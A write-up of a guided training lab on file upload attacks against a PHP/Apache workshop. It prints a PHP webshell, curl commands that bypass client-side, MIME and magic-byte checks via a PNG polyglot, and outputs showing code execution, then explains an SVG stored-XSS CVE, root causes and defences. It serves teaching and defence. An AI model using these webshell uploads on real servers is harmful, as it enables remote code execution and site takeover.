# File Upload Attacks (Easy, Guided) - Web

**HackSmarter lab:** https://www.hacksmarter.org/courses/164a2fad-5d1c-4045-a8cb-56dd0c6fad99/take

> **Chain:** a PHP/Apache "File Upload Workshop" with three levels, each adding a weaker-than-it-looks check. Bypass all three to drop a PHP webshell and get RCE as `www-data`: **(1)** client-side JavaScript validation, **(2)** `Content-Type` (MIME) validation, **(3)** magic-byte deep inspection defeated with a polyglot.
> Plus the real-world case it teaches: the GhostCMS SVG stored-XSS, CVE-2024-23724.

## Target

`Apache/2.4.54` + `PHP/7.4.33`. Three levels, no login, each posting `uploaded_file` to itself; uploads land in a web-served `uploads/` directory. Webshell used throughout:

```php
<?php system($_GET["c"]); ?>
```

## Level 1 - "Security via JavaScript"

The only control is an `onsubmit` JS check and an `accept=".jpg,.jpeg,.png"` attribute. Both live in the browser, so a client that doesn't run the JS just posts the `.php` directly:

```
$ curl -s -F "uploaded_file=@shell.php" -F "submit=Upload" http://$T/level1.php      # "Success -> uploads/shell.php"
$ curl -s "http://$T/uploads/shell.php?c=id;hostname"
  uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Client-side validation is a UX feature, **zero** security.

## Level 2 - "The MIME Police"

The server checks the request's `Content-Type` header (e.g. requires `image/png`). That header is attacker-controlled - spoof it on the multipart part while the body stays PHP:

```
$ curl -s -F "uploaded_file=@shell.php;type=image/png" -F "submit=Upload" http://$T/level2.php
$ curl -s "http://$T/uploads/shell.php?c=id"      # www-data
```

## Level 3 - "Deep Inspection" (magic bytes) -> polyglot

Now the server reads the real file header bytes (e.g. `finfo_file`) and requires a valid PNG signature `89 50 4E 47`. Build a **polyglot**: real PNG magic bytes first (passes the signature check), then the PHP (Apache still executes the `.php`):

```
$ printf '\x89PNG\r\n\x1a\n' > poly.php
$ printf '<?php system($_GET["c"]); ?>' >> poly.php
$ curl -s -F "uploaded_file=@poly.php;type=image/png" -F "submit=Upload" http://$T/level3.php
$ curl -s "http://$T/uploads/poly.php?c=id"       # PNG bytes echo first, then: uid=33(www-data) ...
```

All three levels yield code execution as `www-data`.

## The real-world case it teaches: GhostCMS, CVE-2024-23724

Not every upload bug is server RCE - some target the *admins*. Ghost CMS allowed **SVG** profile pictures. SVGs are XML and can carry a `<script>` tag, so an uploaded SVG becomes **stored XSS**: when an administrator views the attacker's profile, the script runs in the admin's authenticated session and escalates the attacker to admin (or steals the session). That is **CVE-2024-23724** (Tyler Ramsbey / Rhino Security Labs). Blocking `.php`/`.js` is not enough when `.svg` renders in the browser.

## Why it works / root cause

- **Client-side checks** (JS, `accept`) run in the user's environment and are trivially skipped.
- **MIME/`Content-Type` validation** trusts a client-supplied header - spoofable.
- **Magic-byte inspection** verifies the *start* of the file but not what the server will *do* with it; a polyglot satisfies the signature while remaining executable, and the file is stored in an executable, web-served path.
- **Dangerous "image" types:** SVG is XML/scriptable - allowing it without sanitisation is stored XSS.

## Defence

- Validate server-side with an **allow-list** of extension **and** content; never rely on the client or the `Content-Type` header alone.
- Store uploads **outside the web root** (or on a non-executing store), randomise the filename, and never serve user uploads from a PHP-executing directory.
- Strip/deny scriptable "image" formats (SVG) or sanitise their XML; re-encode images server-side.
